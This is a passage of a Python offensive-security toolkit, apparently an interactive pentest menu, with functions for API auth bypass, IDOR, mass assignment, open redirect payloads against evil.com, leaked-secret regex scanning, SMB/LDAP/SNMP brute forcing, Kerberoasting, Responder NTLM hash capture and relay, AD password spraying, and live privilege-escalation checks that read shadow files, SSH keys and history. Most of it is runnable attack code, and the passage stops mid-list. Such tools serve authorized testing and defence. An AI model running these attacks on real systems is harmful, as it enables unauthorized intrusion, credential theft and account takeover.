    print(f"\n{Colors.YELLOW}[*] Fuzzing {len(ENDPOINTS)} endpoints on {base_url}...{Colors.END}\n")
    found = []; lock = threading.Lock()

    def probe(ep):
        url = base_url + prefix + ep
        try:
            r = requests.get(url, headers=headers, timeout=5, allow_redirects=False)
            if r.status_code not in (404, 400, 410):
                color = Colors.RED if r.status_code == 200 else Colors.YELLOW
                with lock:
                    ct = r.headers.get("Content-Type","")
                    print(f"{color}[{r.status_code}] {url}  ({ct[:40]}){Colors.END}")
                    if r.status_code == 200 and len(r.text) > 10:
                        print(f"       {r.text[:80].replace(chr(10),' ')}")
                    found.append((r.status_code, url))
        except: pass

    with concurrent.futures.ThreadPoolExecutor(max_workers=30) as ex:
        ex.map(probe, ENDPOINTS)

    if found and input(f"\n{Colors.CYAN}Test HTTP methods on found endpoints? [y/N]: {Colors.END}").lower()=="y":
        methods = ["GET","POST","PUT","PATCH","DELETE","OPTIONS","HEAD","TRACE"]
        for _, url in found[:5]:
            print(f"\n{Colors.YELLOW}[*] Methods for {url}:{Colors.END}")
            for method in methods:
                try:
                    r = requests.request(method, url, headers=headers, timeout=4, allow_redirects=False)
                    c = Colors.GREEN if r.status_code < 400 else Colors.END
                    print(f"  {c}{method:<8} -> {r.status_code}{Colors.END}")
                except: pass
    print(f"\n{Colors.CYAN}[*] Found {len(found)} accessible endpoint(s){Colors.END}")


def api_auth_tester():
    """74. REST API Auth Bypass Tester"""
    url = input(f"{Colors.CYAN}Target endpoint URL: {Colors.END}")
    print(f"\n{Colors.YELLOW}[*] Testing auth bypass on {url}...{Colors.END}\n")
    issues = []

    # 1 - No auth
    try:
        r = requests.get(url, timeout=5, headers={"Accept":"application/json"})
        if r.status_code == 200:
            print(f"{Colors.RED}[!] Accessible with NO authentication!{Colors.END}")
            issues.append("No auth required")
        else:
            print(f"{Colors.GREEN}[ OK ] No auth -> {r.status_code}{Colors.END}")
    except Exception as e:
        print(f"{Colors.RED}[-] {e}{Colors.END}")

    # 2 - Broken tokens
    bad_tokens = [
        ("Authorization","Bearer null"),
        ("Authorization","Bearer undefined"),
        ("Authorization","Bearer 0"),
        ("Authorization","Bearer "),
        ("Authorization","Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiIxIn0."),
        ("X-API-Key","test"),("X-API-Key","admin"),("X-API-Key","12345"),
    ]
    print(f"\n{Colors.YELLOW}[*] Testing weak/broken tokens...{Colors.END}")
    for header, value in bad_tokens:
        try:
            r = requests.get(url, headers={header:value,"Accept":"application/json"}, timeout=4)
            c = Colors.RED if r.status_code == 200 else Colors.GREEN
            tag = "[!] ACCEPTED!" if r.status_code == 200 else "[ OK ]"
            print(f"{c}{tag} {header}: {value[:35]:<38} -> {r.status_code}{Colors.END}")
            if r.status_code == 200:
                issues.append(f"Weak token accepted: {value[:30]}")
        except: pass

    # 3 - Path bypass
    print(f"\n{Colors.YELLOW}[*] Testing path-level auth bypass...{Colors.END}")
    parsed = urlparse(url); base_path = parsed.path.rstrip("/")
    for bp in [base_path+"/", base_path+"%20", base_path+";", base_path+"?x",
               base_path.lower(), base_path.upper(), "//"+base_path.lstrip("/")]:
        try:
            test_url = parsed._replace(path=bp).geturl()
            r = requests.get(test_url, timeout=4, headers={"Accept":"application/json"})
            if r.status_code == 200:
                print(f"{Colors.RED}[!] Path bypass: {bp} -> 200{Colors.END}")
                issues.append(f"Path bypass: {bp}")
            else:
                print(f"{Colors.GREEN}[ OK ] {bp[:55]} -> {r.status_code}{Colors.END}")
        except: pass

    # 4 - Method override
    print(f"\n{Colors.YELLOW}[*] Testing HTTP method override bypass...{Colors.END}")
    for override_hdr in [{"X-HTTP-Method-Override":"GET"},{"X-Method-Override":"GET"}]:
        try:
            r = requests.post(url, headers={**override_hdr,"Accept":"application/json"}, timeout=4)
            if r.status_code == 200:
                print(f"{Colors.RED}[!] Method override bypass! {list(override_hdr.keys())[0]}{Colors.END}")
                issues.append(f"Method override bypass")
        except: pass

    print(f"\n{Colors.CYAN}[*] {len(issues)} issue(s) found{Colors.END}")


def graphql_introspect():
    """75. GraphQL Introspection + Field Dumper"""
    url   = input(f"{Colors.CYAN}GraphQL endpoint URL: {Colors.END}")
    token = input(f"{Colors.CYAN}Bearer token (blank for none): {Colors.END}").strip()
    headers = {"Content-Type":"application/json","Accept":"application/json"}
    if token: headers["Authorization"] = f"Bearer {token}"

    IQ = """{ __schema { queryType{name} mutationType{name} types { name kind
    fields { name type{name kind ofType{name kind}} args{name type{name kind}} } } } }"""

    print(f"\n{Colors.YELLOW}[*] Running GraphQL introspection on {url}...{Colors.END}\n")
    try:
        r = requests.post(url, headers=headers, json={"query":IQ}, timeout=10)
        if r.status_code != 200:
            print(f"{Colors.RED}[-] HTTP {r.status_code} -- introspection may be disabled{Colors.END}")
            return
        data = r.json()
        if "errors" in data:
            print(f"{Colors.YELLOW}[!] Introspection disabled: {data['errors'][0].get('message','')}{Colors.END}")
            return

        print(f"{Colors.RED}[!] Introspection ENABLED -- full schema exposed!{Colors.END}\n")
        types = data.get("data",{}).get("__schema",{}).get("types",[])
        user_types = [t for t in types if t.get("name") and not t["name"].startswith("__")
                      and t.get("kind") in ("OBJECT","INPUT_OBJECT")]

        for t in user_types:
            print(f"{Colors.CYAN}Type: {t['name']} ({t['kind']}){Colors.END}")
            for field in (t.get("fields") or []):
                fn = field.get("name","")
                ft = field.get("type",{})
                tn = ft.get("name") or (ft.get("ofType") or {}).get("name","?")
                args = [a["name"] for a in (field.get("args") or [])]
                arg_str = f"({', '.join(args)})" if args else ""
                print(f"  {Colors.GREEN}{fn}{arg_str}: {tn}{Colors.END}")
            print()

        dangerous = ["deleteUser","deleteAccount","updateRole","promoteUser","createAdmin","disableUser"]
        all_fields = [f.get("name","") for t in user_types for f in (t.get("fields") or [])]
        for d in dangerous:
            if d in all_fields:
                print(f"{Colors.RED}[!] Dangerous mutation found: {d}{Colors.END}")
    except Exception as e:
        print(f"{Colors.RED}[-] {e}{Colors.END}")


def rate_limit_tester():
    """76. Rate Limit Tester + IP Bypass"""
    url    = input(f"{Colors.CYAN}Target URL: {Colors.END}")
    count  = int(input(f"{Colors.CYAN}Request count [50]: {Colors.END}").strip() or "50")
    delay  = float(input(f"{Colors.CYAN}Delay between requests (s) [0]: {Colors.END}").strip() or "0")
    token  = input(f"{Colors.CYAN}Bearer token (optional): {Colors.END}").strip()
    method = input(f"{Colors.CYAN}Method [GET/POST]: {Colors.END}").strip().upper() or "GET"

    headers = {"Accept":"application/json"}
    if token: headers["Authorization"] = f"Bearer {token}"

    print(f"\n{Colors.YELLOW}[*] Sending {count} requests...{Colors.END}\n")
    results  = defaultdict(int); first_429 = None; times = []

    for i in range(count):
        try:
            t0 = time.time()
            r  = requests.request(method, url, headers=headers, timeout=5)
            times.append(time.time()-t0)
            results[r.status_code] += 1
            if r.status_code == 429 and first_429 is None:
                first_429 = i+1
                print(f"{Colors.RED}[!] Rate limit hit at request #{i+1} -- Retry-After: {r.headers.get('Retry-After','?')}{Colors.END}")
            if i % 10 == 0:
                print(f"  Sent {i}/{count} -- last: {r.status_code}", end="\r")
            if delay: time.sleep(delay)
        except: results["error"] += 1

    print(f"\n")
    for code, cnt in sorted(results.items()):
        c = Colors.RED if str(code)=="429" else Colors.GREEN if str(code).startswith("2") else Colors.YELLOW
        print(f"  {c}HTTP {code}: {cnt}{Colors.END}")
    if times:
        print(f"  Avg response: {sum(times)/len(times)*1000:.0f}ms")

    if 429 not in results:
        print(f"\n{Colors.RED}[!] No rate limiting detected after {count} requests!{Colors.END}")
    else:
        print(f"\n{Colors.GREEN}[+] Rate limiting active (triggered at #{first_429}){Colors.END}")
        print(f"\n{Colors.YELLOW}[*] Testing IP bypass headers...{Colors.END}")
        for hdr in [{"X-Forwarded-For":"1.2.3.4"},{"X-Real-IP":"10.0.0.1"},
                    {"X-Originating-IP":"127.0.0.1"},{"X-Client-IP":"1.2.3.4"}]:
            try:
                r = requests.request(method, url, headers={**headers,**hdr}, timeout=4)
                if r.status_code != 429:
                    print(f"{Colors.RED}[!] Rate limit bypassed with: {list(hdr.keys())[0]}!{Colors.END}")
                else:
                    print(f"{Colors.GREEN}[ OK ] {list(hdr.keys())[0]} -- still 429{Colors.END}")
            except: pass


def mass_assignment_tester():
    """77. Mass Assignment Tester"""
    url    = input(f"{Colors.CYAN}Registration/update endpoint URL: {Colors.END}")
    method = input(f"{Colors.CYAN}Method [POST/PUT/PATCH]: {Colors.END}").strip().upper() or "POST"
    token  = input(f"{Colors.CYAN}Bearer token (optional): {Colors.END}").strip()

    headers = {"Content-Type":"application/json","Accept":"application/json"}
    if token: headers["Authorization"] = f"Bearer {token}"

    PRIVILEGED = {
        "role":          ["admin","superuser","root","staff"],
        "isAdmin":       [True],
        "is_admin":      [True],
        "admin":         [True],
        "verified":      [True],
        "emailVerified": [True],
        "credits":       [9999],
        "balance":       [99999],
        "subscription":  ["premium","enterprise"],
        "plan":          ["premium","paid"],
        "permissions":   ["*","all","admin"],
        "group":         ["admin","staff"],
    }

    print(f"\n{Colors.YELLOW}[*] Sending {len(PRIVILEGED)} privileged field overrides...{Colors.END}\n")
    issues = []

    for field, values in PRIVILEGED.items():
        payload = {field: values[0]}
        try:
            r = requests.request(method, url, headers=headers, json=payload, timeout=5)
            if r.status_code in (200,201):
                reflected = field.lower() in r.text.lower() or str(values[0]).lower() in r.text.lower()
                if reflected:
                    print(f"{Colors.RED}[!] MASS ASSIGNMENT: '{field}' reflected in response!{Colors.END}")
                    issues.append(field)
                else:
                    print(f"{Colors.GREEN}[ OK ] '{field}' -> {r.status_code} (not reflected){Colors.END}")
            else:
                print(f"{Colors.GREEN}[ OK ] '{field}' -> {r.status_code}{Colors.END}")
        except: pass

    print(f"\n{Colors.CYAN}[*] {len(issues)} potential issue(s). Also test nested: {{\"user\":{{\"role\":\"admin\"}}}}{Colors.END}")


def idor_tester():
    """78. IDOR / BOLA Tester"""
    url    = input(f"{Colors.CYAN}URL with object ID (e.g. https://api.site.com/users/123): {Colors.END}")
    token  = input(f"{Colors.CYAN}Your auth token: {Colors.END}").strip()
    token2 = input(f"{Colors.CYAN}Second user token (for cross-account test, optional): {Colors.END}").strip()

    h1 = {"Authorization":f"Bearer {token}","Accept":"application/json"}
    h2 = {"Authorization":f"Bearer {token2}","Accept":"application/json"} if token2 else {}

    id_match = re.search(r'[/=](\d+)[/?]?$', url)
    current_id = int(id_match.group(1)) if id_match else 1
    print(f"\n{Colors.YELLOW}[*] Detected ID: {current_id}. Testing adjacent + edge case IDs...{Colors.END}\n")

    test_ids = list(range(max(1,current_id-5), current_id)) + list(range(current_id+1,current_id+6))
    test_ids += [0, 1, 2, 999999, -1]
    issues = []

    for tid in test_ids:
        test_url = re.sub(r'((?<=/)|(?<==))'+str(current_id)+r'(?=[/?]|$)', str(tid), url)
        if test_url == url: continue
        try:
            r = requests.get(test_url, headers=h1, timeout=4)
            if r.status_code == 200:
                print(f"{Colors.RED}[!] ID {tid} accessible! {len(r.text)} bytes{Colors.END}")
                try:
                    keys = list(r.json().keys())[:5]
                    print(f"    Fields: {keys}")
                except: pass
                issues.append(f"ID {tid}")
            else:
                print(f"{Colors.GREEN}[ OK ] ID {tid} -> {r.status_code}{Colors.END}")
        except: pass

    if token2:
        print(f"\n{Colors.YELLOW}[*] Cross-account test (attacker=user2, victim=user1 object)...{Colors.END}")
        try:
            r = requests.get(url, headers=h2, timeout=4)
            if r.status_code == 200:
                print(f"{Colors.RED}[CRITICAL] User2 accessed User1 object at {url}!{Colors.END}")
                issues.append("Cross-account IDOR")
            else:
                print(f"{Colors.GREEN}[+] Cross-account blocked ({r.status_code}){Colors.END}")
        except Exception as e:
            print(f"{Colors.RED}[-] {e}{Colors.END}")

    print(f"\n{Colors.CYAN}[*] {len(issues)} IDOR finding(s). Also test GUIDs: 00000000-0000-0000-0000-000000000001{Colors.END}")


def api_key_leak_scanner():
    """79. API Key Leak Scanner"""
    target = input(f"{Colors.CYAN}Base URL to scan: {Colors.END}").rstrip("/")

    PATTERNS = {
        "AWS Access Key":    r'AKIA[0-9A-Z]{16}',
        "Google API Key":    r'AIza[0-9A-Za-z\-_]{35}',
        "GitHub Token":      r'ghp_[a-zA-Z0-9]{36}|github_pat_[a-zA-Z0-9_]{82}',
        "Slack Token":       r'xox[baprs]-[0-9a-zA-Z]{10,48}',
        "Stripe Live Key":   r'sk_live_[0-9a-zA-Z]{24}',
        "Private Key":       r'-----BEGIN (RSA |EC |OPENSSH )?PRIVATE KEY',
        "JWT":               r'eyJ[a-zA-Z0-9_-]+\.[a-zA-Z0-9_-]+\.[a-zA-Z0-9_-]+',
        "Generic API Key":   r'(?i)(api[_-]?key|apikey)\s*[=:]\s*["\']?([a-zA-Z0-9\-_]{20,})',
        "Generic Password":  r'(?i)(password|passwd)\s*[=:]\s*["\']([^"\']{6,})["\']',
        "Database URL":      r'(postgres|mysql|mongodb|redis)://[a-zA-Z0-9:@._/\-]+',
        "Heroku Key":        r'[hH]eroku.{0,20}[0-9A-F]{8}-[0-9A-F]{4}-[0-9A-F]{4}-[0-9A-F]{4}-[0-9A-F]{12}',
    }

    PATHS = ["","/","/main.js","/bundle.js","/app.js","/static/js/main.js",
             "/config.js","/env.js","/.env","/web.config","/package.json",
             "/api/config","/api/env","/manifest.json","/asset-manifest.json"]

    print(f"\n{Colors.YELLOW}[*] Scanning for leaked secrets on {target}...{Colors.END}\n")
    total_findings = []

    def scan_text(source, text):
        for label, pattern in PATTERNS.items():
            if re.search(pattern, text):
                match = re.search(pattern, text)
                val = match.group() if match else ""
                print(f"{Colors.RED}[!] {label} in: {source}{Colors.END}")
                print(f"    -> {val[:60]}{'...' if len(val)>60 else ''}")
                total_findings.append(f"{label} in {source}")

    for path in PATHS:
        url = target+path
        try:
            r = requests.get(url, timeout=6, headers={"User-Agent":"Mozilla/5.0"})
            if r.status_code != 200: continue
            content = r.text
            # Also crawl JS references from HTML
            if path in ("","/"): 
                for js in re.findall(r'src=["\']([^"\']*\.js[^"\']*)["\']', content)[:10]:
                    if not js.startswith("http"): js = target+"/"+js.lstrip("/")
                    try:
                        jr = requests.get(js, timeout=5)
                        if jr.status_code == 200: scan_text(js, jr.text)
                    except: pass
            scan_text(url, content)
        except: pass

    print(f"\n{Colors.CYAN}[*] {len(total_findings)} secret(s) found{Colors.END}")


def open_redirect_tester():
    """80. Open Redirect Tester"""
    url = input(f"{Colors.CYAN}Target URL (with query params if any): {Colors.END}")

    PARAMS = ["url","redirect","redirect_url","redirect_to","return","return_to","next",
              "dest","destination","go","goto","link","ref","referrer","callback","continue","target"]
    PAYLOADS = [
        "https://evil.com","//evil.com","https://evil.com%09","https://evil.com%0a",
        "/\\evil.com","javascript:alert(1)","https://evil.com?","\\evil.com",
    ]

    parsed = urlparse(url)
    existing = dict(urllib.parse.parse_qsl(parsed.query))
    print(f"\n{Colors.YELLOW}[*] Testing {len(PARAMS)} params x {len(PAYLOADS)} payloads...{Colors.END}\n")
    issues = []

    for param in PARAMS:
        for payload in PAYLOADS:
            test_params = {**existing, param: payload}
            test_url = parsed._replace(query=urllib.parse.urlencode(test_params)).geturl()
            try:
                r = requests.get(test_url, timeout=4, allow_redirects=False)
                loc = r.headers.get("Location","")
                if r.status_code in (301,302,303,307,308) and "evil.com" in loc:
                    print(f"{Colors.RED}[!] Open redirect! ?{param}={payload[:35]}{Colors.END}")
                    print(f"    Location: {loc}")
                    issues.append(f"?{param}={payload[:25]}")
            except: pass

    print(f"\n{Colors.CYAN}[*] {len(issues)} open redirect(s) found{Colors.END}")


# ══════════════════════════════════════════════════════════════════════════════
#  ACTIVE DIRECTORY / SMB (81-87)
# ══════════════════════════════════════════════════════════════════════════════

def smb_enum():
    """81. SMB Share Enumerator"""
    target = input(f"{Colors.CYAN}Target IP: {Colors.END}")
    user   = input(f"{Colors.CYAN}Username (blank for null session): {Colors.END}").strip()
    passwd = input(f"{Colors.CYAN}Password (blank for null session): {Colors.END}").strip()

    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(3)
    if sock.connect_ex((target, 445)) != 0:
        print(f"{Colors.RED}[-] SMB port 445 closed{Colors.END}")
        return
    sock.close()
    print(f"{Colors.GREEN}[+] Port 445 open\n{Colors.END}")

    tools_found = []
    for tool in ["smbclient","enum4linux"]:
        if _cmd_exists(tool): tools_found.append(tool)
    for cme in ["nxc","crackmapexec"]:
        if _cmd_exists(cme): tools_found.append(cme); break

    if "smbclient" in tools_found:
        cmd = f"smbclient -L //{target} {'-U ' + user + '%' + passwd if user else '-N'} 2>/dev/null"
        print(f"{Colors.CYAN}[*] smbclient:{Colors.END}")
        result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
        print(result.stdout)
        for s in ["ADMIN$","C$","SYSVOL","NETLOGON","Backup","Data","Share"]:
            if s.lower() in result.stdout.lower():
                print(f"{Colors.YELLOW}[!] Interesting share: {s}{Colors.END}")

    for cme in ["nxc","crackmapexec"]:
        if _cmd_exists(cme):
            cmd = f"{cme} smb {target} {'-u ' + user + ' -p ' + passwd if user else '-u \"\" -p \"\"'} --shares 2>/dev/null"
            print(f"\n{Colors.CYAN}[*] {cme}:{Colors.END}")
            subprocess.run(cmd, shell=True)
            break

    if not tools_found:
        print(f"{Colors.YELLOW}[!] No SMB tools found. Install: smbclient, enum4linux, or netexec (pip install netexec){Colors.END}")
        print(f"\n{Colors.CYAN}[*] Manual commands:{Colors.END}")
        print(f"  smbclient -L //{target} -N")
        print(f"  nxc smb {target} -u '' -p '' --shares")


def ldap_anon_test():
    """82. LDAP Anonymous Bind Tester"""
    target = input(f"{Colors.CYAN}Target IP/domain: {Colors.END}")
    port   = int(input(f"{Colors.CYAN}LDAP port [389]: {Colors.END}").strip() or "389")

    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(3)
    if sock.connect_ex((target, port)) != 0:
        print(f"{Colors.RED}[-] LDAP port {port} closed{Colors.END}")
        return
    sock.close()
    print(f"{Colors.GREEN}[+] Port {port} open{Colors.END}\n")

    # Minimal BER-encoded anonymous bind request
    ldap_bind = bytes([0x30,0x0c, 0x02,0x01,0x01, 0x60,0x07, 0x02,0x01,0x03, 0x04,0x00, 0x80,0x00])
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(5)
        sock.connect((target, port))
        sock.send(ldap_bind)
        response = sock.recv(1024)
        sock.close()

        if len(response) >= 8 and response[7] == 0x00:
            print(f"{Colors.RED}[CRITICAL] Anonymous LDAP bind SUCCESSFUL!{Colors.END}")
            print(f"\n{Colors.CYAN}[*] Enumerate with ldapsearch:{Colors.END}")
            print(f"  ldapsearch -x -H ldap://{target} -b '' -s base namingContexts")
            print(f"  ldapsearch -x -H ldap://{target} -b 'DC=domain,DC=com' '(objectClass=user)'")
        else:
            rc = response[7] if len(response) >= 8 else "?"
            print(f"{Colors.GREEN}[+] Anonymous bind rejected (code: 0x{rc:02x}){Colors.END}")
    except Exception as e:
        print(f"{Colors.RED}[-] {e}{Colors.END}")

    if _cmd_exists("ldapsearch"):
        print(f"\n{Colors.CYAN}[*] Running ldapsearch base query...{Colors.END}")
        subprocess.run(f"ldapsearch -x -H ldap://{target}:{port} -b '' -s base 2>&1 | head -20", shell=True)


def kerberoast_hints():
    """83. Kerberoastable Account Finder"""
    print(f"\n{Colors.HEADER}=== Kerberoasting ==={Colors.END}")
    target = input(f"{Colors.CYAN}DC IP: {Colors.END}")
    domain = input(f"{Colors.CYAN}Domain (e.g. corp.local): {Colors.END}")
    user   = input(f"{Colors.CYAN}Username (domain account): {Colors.END}")
    passwd = input(f"{Colors.CYAN}Password: {Colors.END}")

    print(f"\n{Colors.CYAN}[*] Accounts with SPNs can have TGS tickets requested by any auth'd user.{Colors.END}")
    print(f"{Colors.CYAN}    Those tickets are encrypted with the service account password hash.{Colors.END}\n")

    for tool in ["GetUserSPNs.py","impacket-GetUserSPNs"]:
        if _cmd_exists(tool):
            print(f"{Colors.GREEN}[+] Running {tool}...{Colors.END}\n")
            subprocess.run(f"{tool} {domain}/{user}:'{passwd}' -dc-ip {target} -request 2>&1", shell=True)
            break
    else:
        print(f"{Colors.YELLOW}[*] Impacket not found: pip install impacket{Colors.END}")
        print(f"\n{Colors.CYAN}[*] Manual LDAP query for SPNs:{Colors.END}")
        dc_str = ",DC=".join(domain.split("."))
        print(f"  ldapsearch -x -H ldap://{target} -D '{user}@{domain}' -w '{passwd}' \\")
        print(f"    -b 'DC={dc_str}' '(servicePrincipalName=*)' cn servicePrincipalName sAMAccountName")

    print(f"\n{Colors.CYAN}[*] Crack with: hashcat -m 13100 hashes.txt rockyou.txt{Colors.END}")
    print(f"{Colors.CYAN}[*] Defense: use Group Managed Service Accounts (gMSA){Colors.END}")


def rpc_mapper():
    """84. RPC Endpoint Mapper"""
    target = input(f"{Colors.CYAN}Target IP: {Colors.END}")

    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(3)
    if sock.connect_ex((target, 135)) != 0:
        print(f"{Colors.RED}[-] RPC port 135 closed{Colors.END}"); return
    sock.close()
    print(f"{Colors.GREEN}[+] RPC port 135 open\n{Colors.END}")

    for tool in ["rpcdump.py","impacket-rpcdump"]:
        if _cmd_exists(tool):
            subprocess.run(f"{tool} @{target} 2>&1 | head -60", shell=True)
            break
    else:
        print(f"{Colors.YELLOW}[*] Install impacket: pip install impacket{Colors.END}")
        print(f"  rpcdump.py @{target}")
        print(f"  nmap -sV -p 135 --script msrpc-enum {target}")

    print(f"\n{Colors.YELLOW}[*] Scanning RPC-adjacent ports...{Colors.END}")
    for port in [135,139,445,593,1024,1025,49152,49153,49154]:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM); s.settimeout(0.5)
        if s.connect_ex((target, port)) == 0:
            print(f"{Colors.GREEN}[+] {port}/tcp OPEN{Colors.END}")
        s.close()


def snmp_tester():
    """85. SNMP Community String Brute Forcer"""
    target = input(f"{Colors.CYAN}Target IP: {Colors.END}")
    custom = input(f"{Colors.CYAN}Custom community strings CSV (or Enter for defaults): {Colors.END}").strip()

    DEFAULT = ["public","private","community","manager","admin","default","snmp",
               "cisco","monitor","guest","internal","net-snmp","secret","test"]
    communities = [c.strip() for c in custom.split(",")] if custom else DEFAULT

    print(f"\n{Colors.YELLOW}[*] Testing {len(communities)} SNMP community strings on {target}:161...{Colors.END}\n")

    def build_snmp_get(community, req_id=1):
        oid     = bytes([0x06,0x08,0x2b,0x06,0x01,0x02,0x01,0x01,0x01,0x00])
        varbind = b'\x30' + bytes([len(oid)+4]) + oid + b'\x05\x00'
        vbl     = b'\x30' + bytes([len(varbind)]) + varbind
        get_req = (b'\xa0' + bytes([len(vbl)+8]) + b'\x02\x01' + bytes([req_id]) +
                   b'\x02\x01\x00' + b'\x02\x01\x00' + vbl)
        comm    = community.encode()
        return (b'\x30' + bytes([len(get_req)+len(comm)+7]) +
                b'\x02\x01\x00' + b'\x04' + bytes([len(comm)]) + comm + get_req)

    found = []
    for comm in communities:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.settimeout(1.5)
            s.sendto(build_snmp_get(comm), (target, 161))
            data, _ = s.recvfrom(4096); s.close()
            if data and len(data) > 20:
                print(f"{Colors.RED}[!] Valid community string: '{comm}'{Colors.END}")
                desc = re.search(rb'[\x20-\x7e]{10,}', data)
                if desc: print(f"    sysDescr: {desc.group().decode(errors='ignore')[:80]}")
                found.append(comm)
        except: pass

    if found:
        print(f"\n{Colors.RED}[!] Valid: {found}{Colors.END}")
        for c in found:
            print(f"  snmpwalk -v2c -c {c} {target}")
    else:
        print(f"{Colors.GREEN}[+] No valid community strings found{Colors.END}")


def responder_guide():
    """86. NTLM Hash Capture Guide"""
    iface = input(f"{Colors.CYAN}Network interface (e.g. eth0, tun0): {Colors.END}").strip() or "eth0"
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.connect(("8.8.8.8",80))
        your_ip = s.getsockname()[0]; s.close()
    except: your_ip = "YOUR_IP"

    print(f"""
{Colors.CYAN}NTLM Hash Capture with Responder{Colors.END}
Responder poisons LLMNR/NBT-NS/mDNS on the LAN to capture NTLMv1/v2 hashes.

{Colors.YELLOW}Install:{Colors.END}
  sudo apt install responder
  -- OR -- git clone https://github.com/lgandx/Responder

{Colors.RED}Run (as root):{Colors.END}
  sudo responder -I {iface} -wfrd -v            # full poisoning
  sudo responder -I {iface} -A                  # analyze only (passive)

{Colors.YELLOW}Hashes saved to: /usr/share/responder/logs/{Colors.END}

{Colors.CYAN}Crack NTLMv2:{Colors.END}
  hashcat -m 5600 hashes.txt rockyou.txt
  john hashes.txt --wordlist=rockyou.txt

{Colors.CYAN}Relay instead of cracking (if SMB signing disabled):{Colors.END}
  sudo impacket-ntlmrelayx -tf targets.txt -smb2support
  sudo responder -I {iface} -wd   # disable SMB/HTTP first in Responder.conf

{Colors.CYAN}Your IP: {your_ip}{Colors.END}
{Colors.RED}ONLY use on networks you have written authorization to test!{Colors.END}
""")
    if _cmd_exists("responder"):
        print(f"{Colors.GREEN}[+] Responder found on this system{Colors.END}")
        if input(f"{Colors.CYAN}Launch in passive/analyze mode? [y/N]: {Colors.END}").lower()=="y":
            subprocess.run(f"sudo responder -I {iface} -A", shell=True)


def ad_spray():
    """87. AD Password Sprayer (lockout-safe)"""
    target   = input(f"{Colors.CYAN}DC IP or domain: {Colors.END}")
    domain   = input(f"{Colors.CYAN}Domain (e.g. corp.local): {Colors.END}")
    users_f  = input(f"{Colors.CYAN}Users file (one per line): {Colors.END}").strip()
    password = input(f"{Colors.CYAN}Password to spray: {Colors.END}")
    protocol = input(f"{Colors.CYAN}Protocol [smb/ldap/winrm] [smb]: {Colors.END}").strip().lower() or "smb"

    if not os.path.exists(users_f):
        print(f"{Colors.RED}[-] File not found: {users_f}{Colors.END}"); return

    with open(users_f) as f:
        users = [l.strip() for l in f if l.strip()]

    print(f"\n{Colors.RED}[!] LOCKOUT WARNING -- verify the domain policy first!{Colors.END}")
    if input(f"{Colors.CYAN}Confirm authorization + lockout policy verified [yes/N]: {Colors.END}").strip().lower() != "yes":
        print(f"{Colors.YELLOW}[*] Aborted{Colors.END}"); return

    print(f"\n{Colors.YELLOW}[*] Spraying {len(users)} users via {protocol}...{Colors.END}\n")

    for cme in ["nxc","crackmapexec"]:
        if _cmd_exists(cme):
            cmd = f"{cme} {protocol} {target} -u {users_f} -p '{password}' --continue-on-success 2>&1"
            subprocess.run(cmd, shell=True)
            return

    print(f"{Colors.YELLOW}[*] nxc/crackmapexec not found. Install: pip install netexec{Colors.END}")
    print(f"\n{Colors.CYAN}[*] Manual commands:{Colors.END}")
    print(f"  nxc smb {target} -u {users_f} -p '{password}' --continue-on-success")
    print(f"  kerbrute passwordspray -d {domain} --dc {target} {users_f} '{password}'")


# ══════════════════════════════════════════════════════════════════════════════
#  POST-EXPLOITATION RECON (88-93)
# ══════════════════════════════════════════════════════════════════════════════

def linux_privesc_check():
    """88. Linux PrivEsc Checklist (live)"""
    print(f"\n{Colors.HEADER}=== Linux PrivEsc Live Check ==={Colors.END}\n")
    live = platform.system() == "Linux"

    CHECKS = [
        ("Current user & groups",    "id && groups"),
        ("Sudo permissions",          "sudo -l 2>/dev/null"),
        ("SUID binaries",             "find / -perm -4000 -type f 2>/dev/null | head -30"),
        ("SGID binaries",             "find / -perm -2000 -type f 2>/dev/null | head -20"),
        ("Cron jobs",                 "cat /etc/crontab 2>/dev/null; ls /etc/cron* 2>/dev/null"),
        ("Writable /etc/passwd?",     "ls -la /etc/passwd /etc/shadow 2>/dev/null"),
        ("Capabilities",              "getcap -r / 2>/dev/null | head -20"),
        ("Kernel version",            "uname -a"),
        ("Running processes (root)",  "ps aux 2>/dev/null | grep ^root | head -20"),
        ("Internal ports",            "ss -tlnp 2>/dev/null | grep 127"),
        ("NFS exports",               "cat /etc/exports 2>/dev/null"),
        ("SSH keys",                  "find / -name authorized_keys -o -name id_rsa 2>/dev/null | head -10"),
        ("Bash history",              "cat ~/.bash_history 2>/dev/null | tail -15"),
        ("Docker socket",             "ls -la /var/run/docker.sock 2>/dev/null"),
        ("Writable service files",    "find /etc/systemd -writable 2>/dev/null | head -10"),
        ("LD_PRELOAD in sudoers",     "sudo -l 2>/dev/null | grep LD_PRELOAD"),
        ("PATH variable",             "echo $PATH"),
    ]

    for title, cmd in CHECKS:
        print(f"{Colors.CYAN}[>] {title}{Colors.END}")
        if live:
            result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
            output = (result.stdout+result.stderr).strip()
            for line in output.split("\n")[:6]:
                if line.strip(): print(f"    {line}")
        else:
            print(f"    {Colors.YELLOW}CMD: {cmd}{Colors.END}")
        print()

    print(f"{Colors.CYAN}[*] Resources: GTFOBins, LinPEAS, linux-exploit-suggester{Colors.END}")


def windows_privesc_check():
    """89. Windows PrivEsc Checklist (live)"""
    print(f"\n{Colors.HEADER}=== Windows PrivEsc Live Check ==={Colors.END}\n")
    live = platform.system() == "Windows"

    CHECKS = [
        ("Current user & privs",       "whoami /all"),
        ("Local admins",               "net localgroup administrators"),
        ("Hotfixes installed",          'systeminfo | findstr /B /C:"Hotfix"'),
        ("Scheduled tasks",            "schtasks /query /fo LIST /v 2>nul | findstr /B \"Task Name\" \"Run As\" \"Task To Run\""),
        ("AlwaysInstallElevated",      r'reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated 2>nul'),
        ("AutoLogon creds",            r'reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" 2>nul'),
